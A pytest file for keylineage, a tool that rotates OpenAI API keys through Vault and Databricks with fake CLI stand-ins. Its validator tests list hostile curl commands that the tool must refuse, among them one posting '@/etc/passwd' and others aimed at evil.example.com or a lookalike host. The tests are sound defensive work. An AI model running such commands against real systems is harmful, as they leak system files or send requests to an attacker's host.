"""OpenAI's recipe, and `curl` as keylineage writes it: one shape, to a vendor's own host, its admin key from the environment.

The stand-ins (`fake_pinecone.py`) are real programs on the path, so the pipes between them are real. The new
key is a planted string: no test may find it in anything keylineage prints or writes.
"""

from __future__ import annotations

import json
import os
import re
import stat
import sys
from pathlib import Path

import pytest
from fake_pinecone import OPENAI_ACCOUNT, OPENAI_OLD, OPENAI_PROJECT, OPENAI_VALUE

from keylineage.cli import main
from keylineage.rotate import http, openai, recipes
from keylineage.rotate import run as rotate_run
from keylineage.rotate.plan import JSON_VALUE, Plan, PlanError, Step, from_document

HERE = {"VAULT_ADDR": "https://vault.example.com:8200"}
VAULT = "vault:[secret]ml/openai#api_key"
NAME = "OPENAI__PROD__ADMIN__V1"
KEYS = f"https://api.openai.com/v1/organization/projects/{OPENAI_PROJECT}/api_keys"
AUTH = (
    "--variable",
    "%OPENAI_ADMIN_KEY",
    "--expand-header",
    "Authorization: Bearer {{OPENAI_ADMIN_KEY}}",
)
SHAPE = (
    "curl",
    "--silent",
    "--show-error",
    "--fail",
    "--proto",
    "=https",
    "--max-time",
    "60",
    *AUTH,
)


def plan_for(*specs: str, phase: str = "introduce", **more):
    options = {
        "project": OPENAI_PROJECT,
        "service_account": OPENAI_ACCOUNT,
        "old_key": OPENAI_OLD,
        "store": list(specs or [VAULT]),
        "name": NAME,
        **more,
    }
    return recipes.build("openai-api-key", phase, options, HERE)


# --- The plan ------------------------------------------------------------------------------------------


def test_introduce_makes_a_key_for_the_service_account_and_stores_it_with_the_admin_key_on_no_command_line():
    plan = plan_for(VAULT, "aws-sm:app/openai")
    assert [step.id for step in plan.steps] == [
        "vault-secret-there-1",
        "project",
        "service-account",
        "old-key-is-in-the-project",
        "old-key-generation",
        "not-already-made",
        "create-and-store",
        "new-key-id",
        "copy-to-store-2",
    ]
    steps = {step.id: step for step in plan.steps}
    create = steps["create-and-store"]
    assert create.carries_secret and create.effect == "create"
    assert create.pipeline[0] == (*SHAPE, "--request", "POST", "--json", json.dumps({"name": NAME}, separators=(",", ":")), f"https://api.openai.com/v1/organization/projects/{OPENAI_PROJECT}/service_accounts/{OPENAI_ACCOUNT}/api_keys")  # fmt: skip
    assert create.pipeline[1] == JSON_VALUE and create.pipeline[-1][:3] == ("vault", "kv", "patch")
    assert [undo.id for undo in create.undo] == ["find-the-new-key", "delete-the-new-key"]
    assert create.undo[1].pipeline == ((*SHAPE, "--request", "DELETE", f"{KEYS}/<<orphan_key>>"),)
    assert steps["project"].pipeline == ((*SHAPE, "--request", "GET", f"https://api.openai.com/v1/organization/projects/{OPENAI_PROJECT}"),)  # fmt: skip
    assert steps["not-already-made"].select == ("data", "name", NAME, "id") and steps["not-already-made"].expect == ""  # fmt: skip
    assert steps["new-key-id"].capture == "new_key"
    # The first generation: the old key may be named anything but a generation of this name.
    assert steps["old-key-generation"].matches == "(?!OPENAI__PROD__ADMIN__V[0-9]+$).*"
    third = {s.id: s for s in plan_for(name="OPENAI__PROD__ADMIN__V3").steps}
    assert third["old-key-generation"].expect == "OPENAI__PROD__ADMIN__V2"
    assert (
        third["old-key-generation"].says
        == "Check that the old key is generation 2 of OPENAI__PROD__ADMIN"
    )
    # The admin key is named, never written: no command and no input holds a value of it.
    assert "OPENAI_ADMIN_KEY" not in json.dumps(dict(plan.inputs))
    assert dict(plan.inputs) == {
        "name": NAME,
        "old_key": OPENAI_OLD,
        "project": OPENAI_PROJECT,
        "service_account": OPENAI_ACCOUNT,
        "stores": f"{VAULT}, aws-sm:app/openai",
        "vault_address": "https://vault.example.com:8200",
        "vault_namespace": "",
    }
    assert from_document(json.loads(json.dumps(plan.document()))) == plan
    rotate_run.checkable(plan, HERE)


def test_retire_checks_the_new_key_is_active_and_deletes_the_old_one():
    plan = plan_for(phase="retire", new_key="key_new000001")
    assert [step.id for step in plan.steps] == ["project", "old-key-is-in-the-project", "new-key-is-active", "delete-the-old-key"]  # fmt: skip
    assert plan.steps[2].select == ("", "", "", "status") and plan.steps[2].expect == "active"
    assert plan.steps[-1].pipeline == ((*SHAPE, "--request", "DELETE", f"{KEYS}/{OPENAI_OLD}"),)
    rotate_run.checkable(plan, HERE)


@pytest.mark.parametrize(
    ("options", "said"),
    [
        ({"phase": "remove"}, "phase must be one of introduce, retire"),
        ({"project": "p"}, "project must be the id of the project the key is in"),
        ({"project": "../admin"}, "project must be the id"),
        ({"old_key": "sk-abc def"}, "old-key must be the id of the key being replaced"),
        ({"service_account": ""}, "introduce needs service-account"),
        ({"service_account": "svc acct"}, "introduce needs service-account"),
        ({"name": "PINECONE__PROD__PROJECT_EDITOR__V1"}, "name must follow the naming policy's schema for openai"),
        ({"name": "OPENAI__PROD__ADMIN"}, "then the key's generation"),
        ({"phase": "retire"}, "retire needs new-key"),
        ({"phase": "retire", "new_key": OPENAI_OLD}, "retire needs new-key"),
        ({"store": []}, "give one or more distinct stores"),
    ],
)  # fmt: skip
def test_what_is_not_an_id_or_a_name_of_the_policy_is_refused(options, said):
    phase = options.pop("phase", "introduce")
    store = options.pop("store", [VAULT])
    with pytest.raises(PlanError, match=re.escape(said)):
        recipes.build("openai-api-key", phase, {"project": OPENAI_PROJECT, "service_account": OPENAI_ACCOUNT, "old_key": OPENAI_OLD, "store": store, "name": NAME} | options, HERE)  # fmt: skip
    with pytest.raises(PlanError, match="introduce needs the naming policy"):
        openai.plan(OPENAI_PROJECT, OPENAI_ACCOUNT, OPENAI_OLD, stores=[VAULT], name=NAME)


# --- curl, as keylineage writes it ---------------------------------------------------------------------


def test_curl_is_one_shape_to_a_vendor_s_own_host():
    get = http.request("openai", "GET", "/v1/organization/projects/proj_1")
    assert get == (
        *SHAPE,
        "--request",
        "GET",
        "https://api.openai.com/v1/organization/projects/proj_1",
    )
    assert http.refusal(get) == "" and http.read_refusal(get) == ""
    for method, path, body in [
        ("PUT", "/v1/x", None),
        ("GET", "/v1/../admin", None),
        ("GET", "/v1/x%2e%2e", None),
        ("GET", "v1/x", None),
        ("GET", "/v1/x?a=b c", None),
        ("POST", "/v1/x", None),  # a POST has a body
        ("GET", "/v1/x", {"name": "n"}),  # and only a POST
        ("POST", "/v1/x", {"name": 'a"b'}),
        ("POST", "/v1/x", {"name": "@/etc/passwd"}),
    ]:
        with pytest.raises(
            ValueError, match=r"not a request keylineage writes|has a body of plain strings"
        ):
            http.request("openai", method, path, body)


@pytest.mark.parametrize(
    "command",
    [
        (*SHAPE[:-4], "--request", "GET", "https://api.openai.com/v1/x"),  # the key not asked from the environment
        (*SHAPE, "--request", "GET", "--output", "/tmp/x", "https://api.openai.com/v1/x"),  # writes a file
        (*SHAPE, "--request", "POST", "--data", "@/etc/passwd", "https://api.openai.com/v1/x"),  # sends a file
        (*SHAPE, "--request", "GET", "https://evil.example.com/v1/x"),  # another host
        (*SHAPE, "--request", "GET", "https://api.openai.com.evil.example.com/v1/x"),
        (*SHAPE, "--request", "GET", "http://api.openai.com/v1/x"),
        (*SHAPE[:4], *SHAPE[6:], "--request", "GET", "https://api.openai.com/v1/x"),  # any protocol
        (*SHAPE[:-1], "Authorization: Bearer sk-literal", "--request", "GET", "https://api.openai.com/v1/x"),
        (*SHAPE[:-3], "%HOME", *SHAPE[-2:], "--request", "GET", "https://api.openai.com/v1/x"),  # another variable
        (*SHAPE, "--request", "POST", "--json", "[1]", "https://api.openai.com/v1/x"),
        (*SHAPE, "--request", "POST", "--json", "not json", "https://api.openai.com/v1/x"),
        (*SHAPE, "--request", "GET", "--json", '{"a": 1}', "https://api.openai.com/v1/x"),
        ("curl", "https://api.openai.com/v1/x"),
        (*SHAPE, "https://api.openai.com/v1/x"),  # no method
        ("wget", "https://api.openai.com/v1/x"),
    ],
)  # fmt: skip
def test_a_curl_command_of_any_other_shape_is_refused(command):
    assert http.refusal(command) != ""
    assert http.read_refusal(command) != ""


def test_a_check_sends_only_a_get_to_a_path_the_recipe_reads():
    post = http.request("openai", "POST", f"/v1/organization/projects/{OPENAI_PROJECT}/service_accounts/{OPENAI_ACCOUNT}/api_keys", {"name": NAME})  # fmt: skip
    assert http.refusal(post) == ""
    assert (
        http.read_refusal(post) == "a POST changes what the vendor holds: a check sends only a GET"
    )
    other = http.request("openai", "GET", "/v1/organization/admin_api_keys")
    assert (
        http.read_refusal(other)
        == "/v1/organization/admin_api_keys is not a path keylineage reads from api.openai.com"
    )
    # A plan read back whose read is a POST, or whose curl goes elsewhere, is refused before anything runs:
    # each is sealed with a hash of its own, as a doctored file would be.
    built = plan_for()
    doctored = Plan(
        built.recipe,
        built.phase,
        built.inputs,
        (built.steps[0], Step("project", "Check", "read", (post,)), *built.steps[2:]),
    )
    with pytest.raises(PlanError, match="a check runs reads unapproved"):
        rotate_run.checkable(from_document(doctored.document()), HERE)
    elsewhere = (*SHAPE, "--request", "GET", "https://evil.example.com/v1/x")
    doctored = Plan(
        built.recipe,
        built.phase,
        built.inputs,
        (built.steps[0], Step("project", "Check", "read", (elsewhere,)), *built.steps[2:]),
    )
    with pytest.raises(PlanError, match="a step runs a program keylineage does not run"):
        from_document(doctored.document())


# --- The whole change, through real pipes ----------------------------------------------------------------


@pytest.fixture
def tools(tmp_path: Path, monkeypatch) -> Path:
    state = tmp_path / "stores"
    state.mkdir()
    programs = tmp_path / "bin"
    programs.mkdir()
    for name in ("curl", "vault", "databricks"):
        program = programs / name
        program.write_text(f"#!{sys.executable}\nimport sys\nsys.path.insert(0, {str(Path(__file__).parent)!r})\nimport fake_pinecone\nsys.exit(fake_pinecone.main())\n")  # fmt: skip
        program.chmod(program.stat().st_mode | stat.S_IXUSR)
    monkeypatch.setenv("PATH", f"{programs}{os.pathsep}/usr/bin{os.pathsep}/bin")
    monkeypatch.setenv("FAKE_STORES", str(state))
    monkeypatch.setenv("VAULT_ADDR", HERE["VAULT_ADDR"])
    monkeypatch.setenv("OPENAI_ADMIN_KEY", "admin-key-for-the-stand-in")
    monkeypatch.delenv("VAULT_AGENT_ADDR", raising=False)
    monkeypatch.delenv("VAULT_NAMESPACE", raising=False)
    (state / "state.json").write_text(json.dumps({"keys": [], "vault": {"secret/ml/openai": {"api_key": "old", "host": "h1"}}, "kv1": [], "databricks": {}, "openai": {"keys": [{"id": OPENAI_OLD, "name": "prod", "status": "active"}]}}))  # fmt: skip
    return state


def held(state: Path) -> dict:
    return json.loads((state / "state.json").read_text())


BASE = ["rotate", "plan", "openai-api-key", "--project", OPENAI_PROJECT, "--service-account", OPENAI_ACCOUNT, "--old-key", OPENAI_OLD, "--name", NAME]  # fmt: skip


def test_introduce_stores_the_new_key_and_retire_deletes_the_old_one(tools, tmp_path, capfd):
    plan = tmp_path / "plan.json"
    assert (
        main([*BASE, "--store", VAULT, "--store", "databricks:ml/openai", "--out", str(plan)]) == 0
    )
    printed = capfd.readouterr().out
    approved = printed.strip().splitlines()[-1].removeprefix("plan hash: ")
    assert main(["rotate", "check", str(plan)]) == 0
    assert "ok       old-key-generation [read]: prod\n" in capfd.readouterr().out
    assert main(["rotate", "apply", str(plan), "--approve", approved]) == 0
    out, err = capfd.readouterr()
    assert (
        "ok       new-key-id [read]: key_new000001\n" in out
        and "ok       copy-to-store-2 [write]\n" in out
    )
    stored = held(tools)
    assert stored["vault"]["secret/ml/openai"] == {
        "api_key": OPENAI_VALUE,
        "host": "h1",
    }  # its other field is kept
    assert stored["databricks"] == {"ml/openai": OPENAI_VALUE}
    assert [key["name"] for key in stored["openai"]["keys"]] == ["prod", NAME]
    for written in (plan, Path(f"{plan}.log")):
        assert (
            OPENAI_VALUE not in written.read_text()
            and "admin-key-for-the-stand-in" not in written.read_text()
        )
    assert OPENAI_VALUE not in printed + out + err
    # Run again, it stops before anything is made: a key of its name is there.
    assert main(["rotate", "apply", str(plan), "--approve", approved]) == 1
    assert "failed   not-already-made [read]" in capfd.readouterr().out
    assert len(held(tools)["openai"]["keys"]) == 2

    retire = tmp_path / "retire.json"
    assert (
        main([*BASE, "--phase", "retire", "--new-key", "key_new000001", "--out", str(retire)]) == 0
    )
    approved = capfd.readouterr().out.strip().splitlines()[-1].removeprefix("plan hash: ")
    assert main(["rotate", "apply", str(retire), "--approve", approved]) == 0
    assert "ok       new-key-is-active [read]: active\n" in capfd.readouterr().out
    assert [key["id"] for key in held(tools)["openai"]["keys"]] == ["key_new000001"]


def test_a_key_made_that_could_not_be_stored_is_deleted_again(tools, tmp_path, capfd):
    (tools / "fail").write_text("vault kv patch")
    assert main([*BASE, "--store", VAULT, "--out", str(tmp_path / "p.json")]) == 0
    approved = capfd.readouterr().out.strip().splitlines()[-1].removeprefix("plan hash: ")
    assert main(["rotate", "apply", str(tmp_path / "p.json"), "--approve", approved]) == 1
    assert "ok       create-and-store/undo/delete-the-new-key [delete]" in capfd.readouterr().out
    assert [key["id"] for key in held(tools)["openai"]["keys"]] == [OPENAI_OLD]


def test_without_the_admin_key_nothing_is_sent_and_the_plan_stops_at_its_first_read(
    tools, tmp_path, capfd, monkeypatch
):
    monkeypatch.delenv("OPENAI_ADMIN_KEY")
    assert main([*BASE, "--store", VAULT, "--out", str(tmp_path / "p.json")]) == 0
    capfd.readouterr()
    assert main(["rotate", "check", str(tmp_path / "p.json")]) == 1
    assert "failed   project [read]" in capfd.readouterr().out
    assert held(tools)["openai"]["keys"] == [{"id": OPENAI_OLD, "name": "prod", "status": "active"}]


@pytest.mark.parametrize(
    ("step", "url"),
    [
        ("project", f"https://api.openai.com/v1/organization/projects/{OPENAI_PROJECT}"),
        ("service-account", f"https://api.openai.com/v1/organization/projects/{OPENAI_PROJECT}/service_accounts/{OPENAI_ACCOUNT}"),
        ("old-key-is-in-the-project", f"{KEYS}/{OPENAI_OLD}"),
    ],
)  # fmt: skip
def test_an_answer_about_another_object_stops_the_plan_before_a_key_is_made(step, url):
    # A GET by id answers with that id; one that does not, a proxy's or a cache's, is not taken for it.
    plan = plan_for("aws-sm:app/openai")

    def answer(pipeline, secret):
        command = pipeline[0]
        named = command[-1].rsplit("/", 1)[-1]
        found = {"id": "proj_other" if command[-1] == url else named, "name": "prod", "data": []}
        return True, json.dumps(found), ""

    results = rotate_run.execute(plan, True, answer)
    assert [result.id for result in results if result.status == "failed"] == [step]
